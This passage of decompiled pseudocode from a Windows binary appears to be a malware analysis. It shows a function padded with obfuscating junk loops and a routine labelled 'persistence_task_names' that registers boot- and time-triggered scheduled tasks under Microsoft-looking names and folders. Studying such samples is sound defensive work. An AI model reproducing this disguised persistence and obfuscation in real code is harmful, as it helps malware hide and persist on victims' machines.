                                    if ((uVar24 * -0x88d800 >> 0xd & 1) != 0) {
                                      uVar23 = 0;
                                      do {
                                        uVar23 = uVar23 + 1;
                                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                      uVar23 = uVar20;
                                    }
                                    (**(code **)(*local_258 + 0x40))(local_258,local_1e0,uVar23);
                                    uVar24 = uVar20 ^ (uint)&local_7b9 ^ 0x83559c8b;
                                    uVar23 = uVar24 * -0xa1876c9 >> 0xd;
                                    if ((uVar24 * -0xc3b6480 >> 0x19 & 1) != 0) {
                                      uVar23 = 0;
                                      do {
                                        uVar23 = uVar23 + 1;
                                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                      uVar23 = uVar20;
                                    }
                                    (*DAT_1400ab508)(local_1e0,uVar23);
                                  }
                                  uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x38aa7795;
                                  if (((uVar23 * 0x42cf2a80 ^ uVar23 * -0x37a61ab >> 0xd) >> 0x11 &
                                      1) != 0) {
                                    uVar23 = 0;
                                    do {
                                      uVar23 = uVar23 + 1;
                                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                  }
                                  if (((uVar20 ^ (uint)&local_7b9 ^ 0xd0e89c1f) * 0x1de23b80 >> 0x1d
                                      & 1) != 0) {
                                    uVar23 = 0;
                                    do {
                                      uVar23 = uVar23 + 1;
                                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                  }
                                  if ((((uVar20 ^ (uint)&local_7b9) + 0x5accab05 ^ 0x79a4e17c) *
                                       0x4253c800 >> 0x15 & 1) != 0) {
                                    uVar23 = 0;
                                    do {
                                      uVar23 = uVar23 + 1;
                                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                  }
                                  if ((((uVar20 ^ (uint)&local_7b9) + 0xa096703d ^ 0xfb874a52) *
                                       -0x762c8800 >> 0xb & 1) != 0) {
                                    uVar23 = 0;
                                    do {
                                      uVar23 = uVar23 + 1;
                                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                  }
                                  if ((((uVar20 ^ (uint)&local_7b9) + 0x685577d0 ^ 0xe83001ba) *
                                       -0x7f9a8995 >> 0x1b & 1) != 0) {
                                    uVar23 = 0;
                                    do {
                                      uVar23 = uVar23 + 1;
                                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                  }
                                  if ((((uVar20 ^ (uint)&local_7b9) + 0x5b1503b8 ^ 0x349a37f0) *
                                       0x6f8f3449 >> 0x1c & 1) != 0) {
                                    uVar23 = 0;
                                    do {
                                      uVar23 = uVar23 + 1;
                                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                  }
                                  (**(code **)(*local_258 + 0x60))(local_258,0);
                                  FUN_140076fe0((longlong *)&local_258);
                                }
                              }
                              FUN_140077020((longlong *)&local_270);
                            }
                          }
                          uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x22fb9501;
                          uVar24 = uVar23 + 0xc71b1c3f;
                          if ((uVar24 + (uVar23 ^ uVar24) * -0x38e4e3c1 >> 0xd & 1) != 0) {
                            uVar23 = 0;
                            do {
                              uVar23 = uVar23 + 1;
                            } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                          }
                          FUN_14006b050((longlong *)&local_230);
                          uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x3120bc9e;
                          if (((uVar23 * 0xb7f2880 ^ uVar23 * -0x5be901af >> 0xd) >> 0xc & 1) != 0)
                          {
                            uVar23 = 0;
                            do {
                              uVar23 = uVar23 + 1;
                            } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                          }
                          uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x47cdde99;
                          if (((uVar23 * 0x18c90780 ^ uVar23 * -0x67ce6df1 >> 0xd) >> 0x12 & 1) != 0
                             ) {
                            uVar23 = 0;
                            do {
                              uVar23 = uVar23 + 1;
                            } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                          }
                          uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x3c8022e2;
                          uVar24 = uVar23 + 0xa9d2f443;
                          if ((uVar24 + (uVar23 ^ uVar24) * -0x562d0bbd >> 0x19 & 1) != 0) {
                            uVar23 = 0;
                            do {
                              uVar23 = uVar23 + 1;
                            } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                          }
                          uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xbcc6ed5e;
                          uVar24 = uVar23 + 0x8ae6d3c4;
                          if ((uVar24 + (uVar23 ^ uVar24) * -0x75192c3b >> 0x10 & 1) != 0) {
                            uVar23 = 0;
                            do {
                              uVar23 = uVar23 + 1;
                            } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                          }
                          uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x7ac4128e;
                          if (((uVar23 * 0x636f2180 ^ uVar23 * 0x40c6de43 >> 0xd) >> 7 & 1) != 0) {
                            uVar23 = 0;
                            do {
                              uVar23 = uVar23 + 1;
                            } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                          }
                          local_7b4 = (**(code **)(*local_2a0 + 0x88))(local_2a0,&local_238);
                          uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xb3d6678c;
                          uVar24 = uVar23 + 0x3da7395a;
                          if ((uVar24 + (uVar23 ^ uVar24) * 0x3da7395b >> 7 & 1) != 0) {
                            uVar23 = 0;
                            do {
                              uVar23 = uVar23 + 1;
                            } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                          }
                          uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x593a4179;
                          if (((uVar23 * 0x67889280 ^ uVar23 * -0x6d30eedb >> 0xd) >> 10 & 1) != 0)
                          {
                            uVar23 = 0;
                            do {
                              uVar23 = uVar23 + 1;
                            } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                          }
                          if ((local_7b4 < 0) || (local_238 == (longlong *)0x0)) {
                            if ((((uVar20 ^ (uint)&local_7b9) + 0xa780fcf ^ 0xbb077e68) * -0x472c800
                                 >> 0x1c & 1) != 0) {
                              uVar23 = 0;
                              do {
                                uVar23 = uVar23 + 1;
                              } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                            }
                            if ((((uVar20 ^ (uint)&local_7b9) + 0x7fcd727 ^ 0xbd6c70ff) *
                                 -0x7ac13800 >> 0x15 & 1) != 0) {
                              uVar23 = 0;
                              do {
                                uVar23 = uVar23 + 1;
                              } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                            }
                          }
                          else {
                            if (((uVar20 ^ (uint)&local_7b9 ^ 0xbbe2607c) * 0x2191a093 >> 0x13 & 1)
                                != 0) {
                              uVar23 = 0;
                              do {
                                uVar23 = uVar23 + 1;
                              } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                            }
                            uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x36094596;
                            if (((uVar23 * -0x71dbcb80 ^ uVar23 * 0x731c4869 >> 0xd) >> 10 & 1) != 0
                               ) {
                              uVar23 = 0;
                              do {
                                uVar23 = uVar23 + 1;
                              } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                            }
                            if (((uVar20 ^ (uint)&local_7b9 ^ 0xb105f151) * -0x29e0a980 >> 0x1e & 1)
                                != 0) {
                              uVar23 = 0;
                              do {
                                uVar23 = uVar23 + 1;
                              } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                            }
                            uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xb7473830;
                            uVar24 = uVar23 + 0xeb7ebd8b;
                            if ((uVar24 + (uVar23 ^ uVar24) * -0x14814275 >> 9 & 1) != 0) {
                              uVar23 = 0;
                              do {
                                uVar23 = uVar23 + 1;
                              } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                            }
                            uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xfb2eceef;
                            uVar24 = uVar23 + 0x5655bff6;
                            if ((uVar24 + (uVar23 ^ uVar24) * 0x5655bff7 >> 6 & 1) != 0) {
                              uVar23 = 0;
                              do {
                                uVar23 = uVar23 + 1;
                              } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                            }
                            local_7b4 = (**(code **)(*local_238 + 0x60))(local_238,0,&local_240);
                            FUN_14006b090((longlong *)&local_238);
                            if ((((uVar20 ^ (uint)&local_7b9) + 0x491a1a80 ^ 0x4e833cb) *
                                 -0x6eb5a800 >> 0x10 & 1) != 0) {
                              uVar23 = 0;
                              do {
                                uVar23 = uVar23 + 1;
                              } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                            }
                            if ((((uVar20 ^ (uint)&local_7b9) + 0x68426051 ^ 0x96d17ab1) *
                                 -0x6728f800 >> 0x18 & 1) != 0) {
                              uVar23 = 0;
                              do {
                                uVar23 = uVar23 + 1;
                              } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                            }
                            if ((((uVar20 ^ (uint)&local_7b9) + 0xe86f9e4a ^ 0x10ca1d9f) *
                                 0x2c1ea800 >> 0x18 & 1) != 0) {
                              uVar23 = 0;
                              do {
                                uVar23 = uVar23 + 1;
                              } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                            }
                            if ((((uVar20 ^ (uint)&local_7b9) + 0x9fcca3df ^ 0x29107b4c) *
                                 -0x4923276d >> 0x1e & 1) != 0) {
                              uVar23 = 0;
                              do {
                                uVar23 = uVar23 + 1;
                              } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                            }
                            if (-1 < local_7b4) {
                              if ((((uVar20 ^ (uint)&local_7b9) + 0x7c753d59 ^ 0xb676302d) *
                                   0x186ba800 >> 0xd & 1) != 0) {
                                uVar23 = 0;
                                do {
                                  uVar23 = uVar23 + 1;
                                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                              }
                              if (local_240 != (undefined8 *)0x0) {
                                uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x5bc2fe06;
                                if (((uVar23 * 0x4c519880 ^ uVar23 * -0x73675ccf >> 0xd) >> 7 & 1)
                                    != 0) {
                                  uVar23 = 0;
                                  do {
                                    uVar23 = uVar23 + 1;
                                  } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                }
                                if (((uVar20 ^ (uint)&local_7b9 ^ 0x9c38d687) * 0x67f446d >> 0xd & 1
                                    ) != 0) {
                                  uVar23 = 0;
                                  do {
                                    uVar23 = uVar23 + 1;
                                  } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                }
                                uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x1aa75500;
                                uVar24 = uVar23 + 0x746d60f3;
                                if ((uVar24 + (uVar23 ^ uVar24) * 0x746d60f3 >> 0xd & 1) != 0) {
                                  uVar23 = 0;
                                  do {
                                    uVar23 = uVar23 + 1;
                                  } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                }
                                if ((((uVar20 ^ (uint)&local_7b9) + 0xd1867848 ^ 0x1f6e7892) *
                                     -0x3117ff25 >> 0x15 & 1) != 0) {
                                  uVar23 = 0;
                                  do {
                                    uVar23 = uVar23 + 1;
                                  } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                }
                                if ((((uVar20 ^ (uint)&local_7b9) + 0xc5fb16df ^ 0x2cbead09) *
                                     0x2ddeb800 >> 0xd & 1) != 0) {
                                  uVar23 = 0;
                                  do {
                                    uVar23 = uVar23 + 1;
                                  } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                }
                                if ((((uVar20 ^ (uint)&local_7b9) + 0x5eeef2b5 ^ 0x63b404a3) *
                                     -0x284f4800 >> 0x1b & 1) != 0) {
                                  uVar23 = 0;
                                  do {
                                    uVar23 = uVar23 + 1;
                                  } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                }
                                local_7b4 = (**(code **)*local_240)
                                                      (local_240,&DAT_1400a7034,&local_248);
                                if ((((uVar20 ^ (uint)&local_7b9) + 0x88310414 ^ 0xf3268eb8) *
                                     -0x43aa9800 >> 0xf & 1) != 0) {
                                  uVar23 = 0;
                                  do {
                                    uVar23 = uVar23 + 1;
                                  } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                }
                                if (-1 < local_7b4) {
                                  uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x7bb5d3c;
                                  uVar24 = uVar23 + 0x770423c4;
                                  if ((uVar24 + (uVar23 ^ uVar24) * 0x770423c5 >> 0xf & 1) != 0) {
                                    uVar23 = 0;
                                    do {
                                      uVar23 = uVar23 + 1;
                                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                  }
                                  if (local_248 != (longlong *)0x0) {
                                    uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x3cb22de8;
                                    if (((uVar23 * -0x15888c80 ^ uVar23 * -0x542b1119 >> 0xd) >> 0xe
                                        & 1) != 0) {
                                      uVar23 = 0;
                                      do {
                                        uVar23 = uVar23 + 1;
                                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                    }
                                    if (((uVar20 ^ (uint)&local_7b9 ^ 0x559be24c) * 0x463b50af >>
                                         0x12 & 1) != 0) {
                                      uVar23 = 0;
                                      do {
                                        uVar23 = uVar23 + 1;
                                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                    }
                                    if ((((uVar20 ^ (uint)&local_7b9) + 0x4b6a7b3e ^ 0x16068262) *
                                         0x67cae800 >> 0x10 & 1) != 0) {
                                      uVar23 = 0;
                                      do {
                                        uVar23 = uVar23 + 1;
                                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                    }
                                    local_1e8 = FUN_14006ade0(DAT_1400ab4f0,local_1b0);
                                    if (local_1e8 == 0) {
                                      if ((((uVar20 ^ (uint)&local_7b9) + 0x94d8c0bd ^ 0xbba39daa) *
                                           -0x25174800 >> 0x15 & 1) != 0) {
                                        uVar23 = 0;
                                        do {
                                          uVar23 = uVar23 + 1;
                                        } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                      }
                                      local_7b4 = -0x7ff8fff2;
                                    }
                                    else {
                                      uVar24 = uVar20 ^ (uint)&local_7b9 ^ 0x8874ab69;
                                      uVar23 = uVar24 * -0x5d4f4241 >> 0xd;
                                      if (((uVar24 * 0x585edf80 ^ uVar23) >> 10 & 1) != 0) {
                                        uVar23 = 0;
                                        do {
                                          uVar23 = uVar23 + 1;
                                        } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                        uVar23 = uVar20;
                                      }
                                      local_7b4 = (**(code **)(*local_248 + 0x58))
                                                            (local_248,local_1e8,uVar23);
                                      (*DAT_1400ab508)(local_1e8);
                                      if (-1 < local_7b4) {
                                        if ((((uVar20 ^ (uint)&local_7b9) + 0x666d5668 ^ 0x722984ec)
                                             * 0x26942800 >> 0x16 & 1) != 0) {
                                          uVar23 = 0;
                                          do {
                                            uVar23 = uVar23 + 1;
                                          } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                        }
                                        FUN_14006b0d0((longlong *)&local_248);
                                        FUN_14006b110((longlong *)&local_240);
                                        local_200 = FUN_14006ade0(DAT_1400ab4f0,local_1a8);
                                        if (local_200 == 0) {
                                          uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x4a10e027;
                                          if (((uVar23 * 0x4e760180 ^ uVar23 * -0x496313fd >> 0xd)
                                               >> 9 & 1) != 0) {
                                            uVar23 = 0;
                                            do {
                                              uVar23 = uVar23 + 1;
                                            } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                          }
                                          uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x84860de9;
                                          uVar24 = uVar23 + 0xdafb6b00;
                                          if ((uVar24 + (uVar23 ^ uVar24) * -0x250494ff >> 9 & 1) !=
                                              0) {
                                            uVar23 = 0;
                                            do {
                                              uVar23 = uVar23 + 1;
                                            } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                          }
                                          local_7b4 = -0x7ff8fff2;
                                        }
                                        else {
                                          uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xa2bf969b;
                                          if (((uVar23 * -0x216e7f80 ^ uVar23 * 0x7bbd2301 >> 0xd)
                                               >> 0xc & 1) != 0) {
                                            uVar23 = 0;
                                            do {
                                              uVar23 = uVar23 + 1;
                                            } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                          }
                                          uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x7125cd95;
                                          uVar24 = uVar23 + 0x271dee81;
                                          if ((uVar24 + (uVar23 ^ uVar24) * 0x271dee81 >> 0x15 & 1)
                                              != 0) {
                                            uVar23 = 0;
                                            do {
                                              uVar23 = uVar23 + 1;
                                            } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                          }
                                          (**(code **)(*local_268 + 0x78))(local_268,local_200,0);
                                          local_138 = local_288;
                                          local_130 = local_280;
                                          local_128 = local_278;
                                          local_150 = local_288;
                                          local_148 = local_280;
                                          local_140 = local_278;
                                          local_168 = local_288;
                                          local_160 = local_280;
                                          local_158 = local_278;
                                          local_7b4 = (**(code **)(*local_268 + 0x88))
                                                                (local_268,local_200,local_2a0,6,
                                                                 &local_168,&local_150,3,&local_138,
                                                                 &local_1f0);
                                          (*DAT_1400ab508)(local_200);
                                          if (-1 < local_7b4) {
                                            if ((((uVar20 ^ (uint)&local_7b9) + 0xed82fcc5 ^
                                                 0xbea7409d) * 0x2de2c800 >> 0xe & 1) != 0) {
                                              uVar23 = 0;
                                              do {
                                                uVar23 = uVar23 + 1;
                                              } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                            }
                                            if (((uVar20 ^ (uint)&local_7b9 ^ 0x9aec845e) *
                                                 0x5e529fe5 >> 0xd & 1) != 0) {
                                              uVar23 = 0;
                                              do {
                                                uVar23 = uVar23 + 1;
                                              } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                            }
                                            if (local_1f0 != 0) {
                                              if ((((uVar20 ^ (uint)&local_7b9) + 0x4782e6c9 ^
                                                   0xe6d7a1ae) * -0x55c4c800 >> 0x1d & 1) != 0) {
                                                uVar23 = 0;
                                                do {
                                                  uVar23 = uVar23 + 1;
                                                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                              }
                                              FUN_14006b150(&local_1f0);
                                              goto LAB_140076d0d;
                                            }
                                          }
                                          if (((uVar20 ^ (uint)&local_7b9 ^ 0xedd173d5) * 0x6c43bb80
                                               >> 0x17 & 1) != 0) {
                                            uVar23 = 0;
                                            do {
                                              uVar23 = uVar23 + 1;
                                            } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                          }
                                          uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x74c42dc7;
                                          uVar24 = uVar23 + 0x9bbb73d6;
                                          if ((uVar24 + (uVar23 ^ uVar24) * -0x64448c29 >> 0x15 & 1)
                                              != 0) {
                                            uVar23 = 0;
                                            do {
                                              uVar23 = uVar23 + 1;
                                            } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                          }
                                        }
                                      }
                                    }
                                    goto LAB_140076d0d;
                                  }
                                }
                                uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x37ad382f;
                                if (((uVar23 * -0x72eea680 ^ uVar23 * 0x431a22b3 >> 0xd) >> 0xd & 1)
                                    != 0) {
                                  uVar23 = 0;
                                  do {
                                    uVar23 = uVar23 + 1;
                                  } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                }
                                uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xfaa1cf89;
                                uVar24 = uVar23 + 0xec3452b9;
                                if ((uVar24 + (uVar23 ^ uVar24) * -0x13cbad47 >> 0x14 & 1) != 0) {
                                  uVar23 = 0;
                                  do {
                                    uVar23 = uVar23 + 1;
                                  } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                }
                              }
                            }
                          }
                          goto LAB_140076d0d;
                        }
                      }
                      uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x7e8f64b9;
                      uVar24 = uVar23 + 0xbe9464a;
                      local_2b4 = (uVar24 + (uVar23 ^ uVar24) * 0xbe9464b >> 0x11 & 1) == 0;
                      if (!(bool)local_2b4) {
                        uVar23 = 0;
                        do {
                          uVar23 = uVar23 + 1;
                        } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                        local_2b0 = 0;
                      }
                      goto LAB_140076d0d;
                    }
                  }
                  local_2f4 = ((uVar20 ^ (uint)&local_7b9 ^ 0x6da1ee46) * 0x101edd80 >> 0x16 & 1) ==
                              0;
                  if (!(bool)local_2f4) {
                    uVar23 = 0;
                    do {
                      uVar23 = uVar23 + 1;
                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                    local_2f0 = 0;
                  }
                  goto LAB_140076d0d;
                }
              }
              local_354 = (((uVar20 ^ (uint)&local_7b9) + 0x4eb7eea8 ^ 0x79f5a822) * 0x3742468b >>
                           0x1b & 1) == 0;
              if (!(bool)local_354) {
                uVar23 = 0;
                do {
                  uVar23 = uVar23 + 1;
                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                local_350 = 0;
              }
            }
          }
          goto LAB_140076d0d;
        }
      }
      local_534 = ((uVar20 ^ (uint)&local_7b9 ^ 0x5ef1690c) * 0x27791880 >> 0x1a & 1) == 0;
      if (!(bool)local_534) {
        uVar23 = 0;
        do {
          uVar23 = uVar23 + 1;
        } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
        local_530 = 0;
      }
      goto LAB_140076d0d;
    }
  }
  local_6bc = ((uVar20 ^ (uint)&local_7b9 ^ 0xc1a22dac) * 0x559b6b80 >> 0x14 & 1) == 0;
  if (!(bool)local_6bc) {
    uVar23 = 0;
    do {
      uVar23 = uVar23 + 1;
    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
    local_6b8 = 0;
  }
LAB_140076d0d:
  FUN_14006b150(&local_1f0);
  FUN_14006b0d0((longlong *)&local_248);
  FUN_14006b110((longlong *)&local_240);
  FUN_14006b090((longlong *)&local_238);
  FUN_140077020((longlong *)&local_270);
  FUN_14006b050((longlong *)&local_230);
  FUN_14006af80((longlong *)&local_228);
  FUN_14006af00((longlong *)&local_2a8);
  FUN_14006aec0((longlong *)&local_220);
  FUN_14006af40((longlong *)&local_218);
  FUN_14006b190((longlong *)&local_2a0);
  FUN_14006ae30((longlong *)&local_268);
  FUN_14006b1d0((longlong *)&local_290);
  if (DAT_1400c3840 != (code *)0x0) {
    if (((uVar20 ^ (uint)&local_7b9 ^ 0x3c9cf024) * -0x26701629 >> 0x13 & 1) != 0) {
      uVar23 = 0;
      do {
        uVar23 = uVar23 + 1;
      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
    }
    (*DAT_1400c3840)();
  }
  uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xc2e2c49d;
  uVar24 = uVar23 + 0x25b94b8d;
  if ((uVar24 + (uVar23 ^ uVar24) * 0x25b94b8d >> 0x19 & 1) != 0) {
    uVar23 = 0;
    do {
      uVar23 = uVar23 + 1;
    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
  }
  if ((((uVar20 ^ (uint)&local_7b9) + 0xb5180ccc ^ 0x9efd522d) * 0x2be55ee1 >> 0x16 & 1) != 0) {
    uVar20 = 0;
    do {
      uVar20 = uVar20 + 1;
    } while (uVar20 < ((uint)&local_7b9 & 3) + 1);
  }
  return local_7b4;
}

/* ---- str_140076f40 @ 0x140076f40 ---- */
longlong str_140076f40(void)

{
  FUN_1400a5c80(0x1400a7b38,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0xc70);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0xc70;
}

/* ---- str_140076f90 @ 0x140076f90 ---- */
longlong str_140076f90(void)

{
  FUN_1400a5ce0(0x1400a7b8c,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0xcd0);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0xcd0;
}

/* ---- FUN_140076fe0 @ 0x140076fe0 ---- */
void FUN_140076fe0(longlong *param_1)

{
  if (*param_1 != 0) {
    (**(code **)(*(longlong *)*param_1 + 0x10))();
    *param_1 = 0;
  }
  return;
}

/* ---- FUN_140077020 @ 0x140077020 ---- */
void FUN_140077020(longlong *param_1)

{
  if (*param_1 != 0) {
    (**(code **)(*(longlong *)*param_1 + 0x10))();
    *param_1 = 0;
  }
  return;
}

/* ---- persistence_task_names @ 0x140077060 ---- */
void persistence_task_names(void)

{
  LPCWSTR pWVar1;
  LPCWSTR pWVar2;
  WCHAR local_218 [264];
  
  FUN_140040280((undefined1 *)local_218,0,0x208);
  GetModuleFileNameW((HMODULE)0x0,local_218,0x104);
  pWVar1 = (LPCWSTR)str_140077150() /* "\Microsoft\Windows\SoftwareProtectionPlatform" */;
  pWVar2 = (LPCWSTR)str_1400771a0() /* "SvcRestartTaskWindowsLogins" */;
  persistence_task_boottrigger(local_218,pWVar2,pWVar1,0);
  pWVar1 = (LPCWSTR)str_1400771f0() /* "\Microsoft\Windows\RegisterDeviceAccountChange" */;
  pWVar2 = (LPCWSTR)str_140077240() /* "ProgramDataUpdate" */;
  persistence_task_boottrigger(local_218,pWVar2,pWVar1,5);
  pWVar1 = (LPCWSTR)str_140077290() /* "\Microsoft\Windows\EDP" */;
  pWVar2 = (LPCWSTR)str_1400772e0() /* "ScheduledDef" */;
  persistence_task_boottrigger(local_218,pWVar2,pWVar1,0xf);
  pWVar1 = (LPCWSTR)str_140077330() /* "\Microsoft\Location" */;
  pWVar2 = (LPCWSTR)str_140077380() /* "MicrosoftUpdaterMachineCore" */;
  persistence_task_timetrigger(local_218,pWVar2,pWVar1,0x1e);
  return;
}

/* ---- str_140077150 @ 0x140077150 ---- */
longlong str_140077150(void)

{
  FUN_1400a5d40(0x1400a7baa,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0xcf0);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0xcf0;
}

/* ---- str_1400771a0 @ 0x1400771a0 ---- */
longlong str_1400771a0(void)

{
  FUN_1400a5da0(0x1400a7c06,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0xd50);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0xd50;
}

/* ---- str_1400771f0 @ 0x1400771f0 ---- */
longlong str_1400771f0(void)

{
  FUN_1400a5e00(0x1400a7c3e,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0xd90);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0xd90;
}

/* ---- str_140077240 @ 0x140077240 ---- */
longlong str_140077240(void)

{
  FUN_1400a5e60(0x1400a7c9c,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0xdf0);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0xdf0;
}

/* ---- str_140077290 @ 0x140077290 ---- */
longlong str_140077290(void)

{
  FUN_1400a5ec0(0x1400a7cc0,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0xe20);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0xe20;
}

/* ---- str_1400772e0 @ 0x1400772e0 ---- */
longlong str_1400772e0(void)

{
  FUN_1400a5560(0x1400a7cee,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0xe50);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0xe50;
}

/* ---- str_140077330 @ 0x140077330 ---- */
longlong str_140077330(void)

{
  FUN_1400a5f20(0x1400a7d08,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0xe70);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0xe70;
}

/* ---- str_140077380 @ 0x140077380 ---- */
longlong str_140077380(void)

{
  FUN_1400a5da0(0x1400a7d30,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0xea0);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0xea0;
}

